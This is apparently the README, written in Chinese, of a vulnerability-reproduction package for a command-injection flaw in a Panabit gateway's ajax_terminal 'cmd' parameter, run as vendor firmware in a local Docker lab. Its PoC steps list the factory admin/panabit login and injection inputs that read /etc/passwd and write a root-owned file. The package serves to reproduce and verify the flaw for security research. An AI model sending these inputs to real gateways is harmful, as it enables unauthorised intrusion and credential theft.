# Panabit PanabitFREE TANGr7p5 固件拟真镜像 + CVE-2026-158145 复现交付

本目录是 **Panabit Smart Application Gateway（PanabitFREE TANGr7，Linux x86-64）TANGr7p5** 的完整固件拟真镜像
与 **CVE-2026-158145**（`admin/cgi-bin/system/ajax_terminal` 的 `cmd` 参数 OS 命令注入，CWE-77/CWE-78，CVSS 9.9）
复现交付。版本说明与回退原因见 `FIRMWARE.md`（公告是 TANGr7p10，已下架；本镜像用同分支 TANGr7p5，代码逐行一致）。

## 交付清单

| 文件 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约：镜像 role=firmware、固件溯源、改动集、checks、verification（`firmware-verify.sh` 实测回写）、tar 校验和、CVE 条目 PASS（含 nonce/pcap） |
| `panabit_tangr7p5_full-r7p5.tar` | 镜像 tar（`docker load` 后可得到 `panabit_tangr7p5_full:r7p5`；sha256/字节数见 `MANIFEST.json`） |
| `FIRMWARE.md` | 固件来源/校验、提取与 rootfs、改动集、仿真方式与已知偏差、凭据、验证结果 |
| `REPORT-CVE-2026-158145.md` | 漏洞复现报告（对照/触发、PCAP 摘要、根因逐行、边界） |
| `poc/cve-2026-158145.py` | 可独立运行的 PoC（末行 `REPRO_VERDICT: PASS ...`） |
| `evidence/CVE-2026-158145.pcap` | 400 帧真实抓包，含本次 nonce（`evidence/SHA256SUMS` / `evidence/MAP.tsv`） |
| `docs/CVE-2026-158145-nvd-candidates.md` | NVD / CVE.org 关键词扩展检索候选记录（已选 0 条） |

## 镜像使用（一键）

```bash
docker load -i panabit_tangr7p5_full-r7p5.tar      # -> panabit_tangr7p5_full:r7p5
docker image inspect --format '{{.Id}}' panabit_tangr7p5_full:r7p5
docker run -d --name pb-cve-158145 \
  -p 127.0.0.1:18443:18443 -p 127.0.0.1:28080:18080 \
  panabit_tangr7p5_full:r7p5
sleep 3
curl -sS  --noproxy '*' -o /dev/null -w '%{http_code}\n' http://127.0.0.1:28080/login/login.cgi    # 200 原厂登录页（明文，验收用）
curl -skS --noproxy '*' -o /dev/null -w '%{http_code}\n' https://127.0.0.1:18443/login/login.cgi   # 200 原厂管理口（TLS）
```

- 容器内端口：`18443` = 原厂 TLS 管理口（`ssl=1`，端口由默认 443 改为 18443）；`18080` = 同一原厂 `ipe_httpd` 的明文实例
  （`ssl=0`，只为验收探针与明文 nonce 取证）。
- 镜像内运行的是**原厂完整 live rootfs + 原厂 Panabit payload**，原生 x86-64 直接执行原厂 `/usr/panabit/bin/ipe_httpd`
  （无 qemu、无 binfmt、无 `--privileged`/`--cap-add`/`--device`/`--network host`）。
- **安全警告**：Web 管理界面出厂口令弱（`admin` / `panabit`），且出厂默认不启用额外防护；`-p`/`-P` 会把管理口发布到宿主网卡。
  **仅限本地隔离实验环境，严禁暴露公网或不可信网络。**

## 复现 CVE-2026-158145（一键，含抓包 + nonce 校验 + 回写 MANIFEST）

```bash
# 容器已按上面启动（18443 -> 容器 18443，28080 -> 容器 18080）
PANABIT_PLAIN_TARGET=http://127.0.0.1:28080 \
bash <kit>/scripts/repro-verify.sh poc/cve-2026-158145.py \
     --target https://127.0.0.1:18443 --cve CVE-2026-158145 --project . \
     --capture-filter "tcp port 18443 or tcp port 28080" --update-manifest
# 末行：REPRO_VERIFY: PASS
```

只跑 PoC（不抓包）：`REPRO_NONCE=manual python3 poc/cve-2026-158145.py --target https://127.0.0.1:18443 --plain-target http://127.0.0.1:28080`

PoC 做的事（登录 → 对照 → 触发）：
1. `POST /login/user.cgi`（`action=local_login&palang=ch`，`username`/`password` 为原厂 `esctool` 编码值，即出厂 `admin`/`panabit`）拿会话 Cookie；
2. 对照：无 Cookie → 302；`cmd=ps;id` → `{"code":1,"msg":"INV_CMD!"}`；`cmd=cat /etc/passwd` → 正文空；
3. 触发：`cmd=grep -a root /etc/passwd` → 响应体直接回显 `/etc/passwd` 的 root 行；`cmd=ps>/root/cve_158145_probe` 写出 root 权限文件并回读；
4. 同一会话在明文实例 18080 上重复触发（让本次 nonce 以明文出现在 PCAP 中）。

## 固件镜像验收（firmware-verify）

```bash
bash <kit>/scripts/firmware-verify.sh panabit_tangr7p5_full:r7p5 --project . --wait 60 --update-manifest
# 末行：FIRMWARE_VERIFY: PASS checks=3   （含 restart 后复测；verification 已写入 MANIFEST）
```

3 条 checks：原厂登录页 HTTP 200（含 `paui-login`）、`/cgi-bin/system/ajax_terminal` 无会话 POST 返回 302（会话门）、18443 TCP 可达。

## 门禁

```bash
bash <kit>/scripts/clean-delivery.sh .
# 末行：CLEAN_DELIVERY: PASS
```

## 边界与说明（详见 `REPORT-CVE-2026-158145.md` §7 / `FIRMWARE.md`）

- 版本：公告 TANGr7p10 固件已从官方下载中心下架，本镜像为同分支 TANGr7p5（`fallback: true`，原因见 `FIRMWARE.md`）；
  TANGr8 升级包只做源码对照（同漏洞函数仍在），未构建镜像。
- 镜像只运行原厂用户态管理面 `ipe_httpd`（CVE 所在组件）；未加载 `panaos` 数据面内核模块、未运行 `ipectrl`/`floweye`，
  不是整机/内核级仿真（`emulation.limitations` 已逐条列出）。
- 公开分析里的“持久化 root RCE 整链（`ifadmin.conf` + `ajax_sac_ap`）”未复现（本镜像无该业务数据面配置）；
  “读 `/etc/shadow`”在该 rootfs 不存在（口令哈希内联在 `/etc/passwd`）。
- 扩展检索（`expand.enabled=true`）：关键词 `smart-application-gateway`，命中 12、已选 0（无可复现的同产品 AV:N 候选），
  记录在 `docs/CVE-2026-158145-nvd-candidates.md`。
